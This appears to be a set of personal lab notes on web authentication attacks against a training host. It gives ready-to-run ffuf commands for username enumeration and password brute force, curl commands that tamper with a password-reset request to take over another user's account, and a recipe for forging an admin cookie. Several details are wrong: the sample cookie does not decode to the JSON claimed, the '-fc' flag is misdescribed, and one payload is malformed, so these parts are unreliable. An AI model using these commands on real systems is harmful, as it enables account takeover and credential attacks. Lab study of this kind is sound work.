#web 
## Using ffuf

Ffuf can be used both for enumeration and brute force. There are many flags that are good-to-be-known. These are:
- `-X`: used to set the request method (usually POST and GET)
- `-d`: it specifies the data we are going to send
- `-H`: additional header information (Content-Type e.g)
- `-mr`: response text we've got back ("username already exist" e.g)
- `-fc`: For a positive match to a status code (200 e.g)

1. User enumeration example: 
`ffuf -w /usr/share/wordlists/SecLists/Usernames/Names/names.txt -X POST -d "username=FUZZ&email=x&password=x&cpassword=x" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.68.83/customers/signup -mr "username already exists"`

2. Brute Force:
`ffuf -w valid_usernames.txt:W1,/usr/share/wordlists/SecLists/Passwords/Common-Credentials/10-million-password-list-top-100.txt:W2 -X POST -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.68.83/customers/login -fc 200`

# Login Flaw example

This is a bit more complex, but basically we're attacking a process. Let us check an example:
We reset a password on a website, and the authentication requires an email and a username. With the `-d` flag using **curl**, we can manipulate who get's the email. and whose email has it authenticated with. We have the user **robert**. The curl command in this case, looks like `curl 'http://10.10.68.83/customers/reset?email=robert%40acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert'`. In this case, Robert gets email for it. But we can register an account, and then log in. As we send the following command `curl 'http://10.10.68.83/customers/reset?email=robert@acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert&email newuser@customer.acmeitsupport.thm'`, we get the ticket, which allows us to login us into his account, and even to reset the password.

# Cookie Tampering

If we are able to decode the cookie, we can manipulate it, and inject it so it can even log us in. Let's say we have a cookie `VEhNe0JBU0U2NF9FTkNPRElOR30=`. The encoded form of it is `{"id":1,"admin":false}`. If we rewrite it, and set it to true, we can paste the encoded form of it, and it should log us in